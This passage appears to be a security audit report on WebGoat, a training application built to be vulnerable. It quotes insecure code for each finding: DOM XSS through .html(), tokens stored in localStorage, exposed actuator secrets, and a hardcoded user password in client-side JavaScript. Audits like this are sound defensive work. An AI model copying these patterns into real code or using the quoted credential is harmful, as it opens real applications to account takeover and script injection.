- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over the web with `show-details=always`. These endpoints reveal configuration properties, including the keystore password, OAuth client secret, and database connection details (values are shown unless sanitization is explicitly hardened). An attacker with network access to the application can retrieve these secrets and configuration details to further attacks.

### [LOW] Verbose error pages disclose stack traces
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Stack traces are always included in error responses, leaking internal class names, file paths, library versions, and potentially sensitive data from exception messages, aiding attackers in fingerprinting and exploiting other vulnerabilities.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: If the environment variable is not set, the keystore is decrypted with the well-known default password `password`. Combined with the keystore being shipped in the classpath (`classpath:goatkeystore.pkcs12`), anyone with the artifact can extract the private key.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side code
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for user 'Jerry' is hardcoded in JavaScript served to the browser. Anyone can view the page source and obtain valid credentials, allowing authentication as that user and defeating the login control entirely.

### [MEDIUM] Sensitive tokens stored in localStorage (XSS-stealable)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-522 (insecure credential storage) / CWE-916
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in `localStorage`, which is accessible to any JavaScript running on the page. Any XSS vulnerability allows an attacker to exfiltrate both tokens, including the long-lived refresh token, enabling session hijacking and persistent token minting. HttpOnly cookies would mitigate this.

### [LOW] Refresh token flow uses undefined variables / wrong key
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:28,38-39`
- **CWE**: CWE-829 / broken token rotation
- **Evidence**:
```
localStorage.getItem('refreshToken');
...
localStorage.setItem('access_token', apiToken);
localStorage.setItem('refresh_token', refreshToken);
```
- **Explanation**: The code reads the non-existent key `refreshToken` and assigns undefined variables `apiToken`/`refreshToken` into storage on token refresh. This broken rotation logic means stale/invalid tokens may overwrite valid ones, breaking session invalidation and potentially leaving old tokens active (token rotation never actually occurs).

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via un-sanitized injection of server response into feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The AJAX response's `feedback` and `output` fields (which in WebGoat lessons echo user-supplied input, e.g. reflected values from attack forms) are inserted into the DOM with `.html()` without any sanitization. Worse, `removeSlashesFromJSON` (line 168) actively strips backslash escapes (`\u003c` → `<`), defeating any server-side escaping of `<`, `>`, quotes, etc. An attacker who can get malicious content into a lesson response (e.g., a stored/reflected value in an assignment output, or a malicious lesson HTML page) achieves arbitrary JavaScript execution in the victim's session (cookie theft, actions on behalf of the user). Use `.text()` or a sanitizer (DOMPurify) instead.

### [MEDIUM] Arbitrary function invocation from attacker-controllable HTML attributes
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:86-95`
- **CWE**: CWE-79
- **Evidence**:
```js
var prepareDataFunctionName = $(curForm).attr('prepareData');
...
var submitData = (typeof webgoat.customjs[prepareDataFunctionName] === 'function') ? webgoat.customjs[prepareDataFunctionName]() : $(curForm).serialize();
...
var additionalHeaders = (typeof webgoat.customjs[additionalHeadersFunctionName] === 'function') ? webgoat.customjs[additionalHeadersFunctionName]() : ...
```
- **Explanation**: Callback function names are read from form attributes embedded in lesson HTML content. Since lesson content can be supplied/modified by a user (lesson authoring/import features) or injected via the XSS above, an attacker-controlled page can cause execution of any function reachable on the `webgoat.customjs` object, and `additionalHeaders` returned from such a function are passed directly as AJAX headers (line 108), enabling header injection into requests (e.g., CSRF-token manipulation or SSRF-ish header control). Combined with the XSS above this gives full script execution; standalone it allows invoking arbitrary whitelisted custom functions with attacker-chosen arguments context.
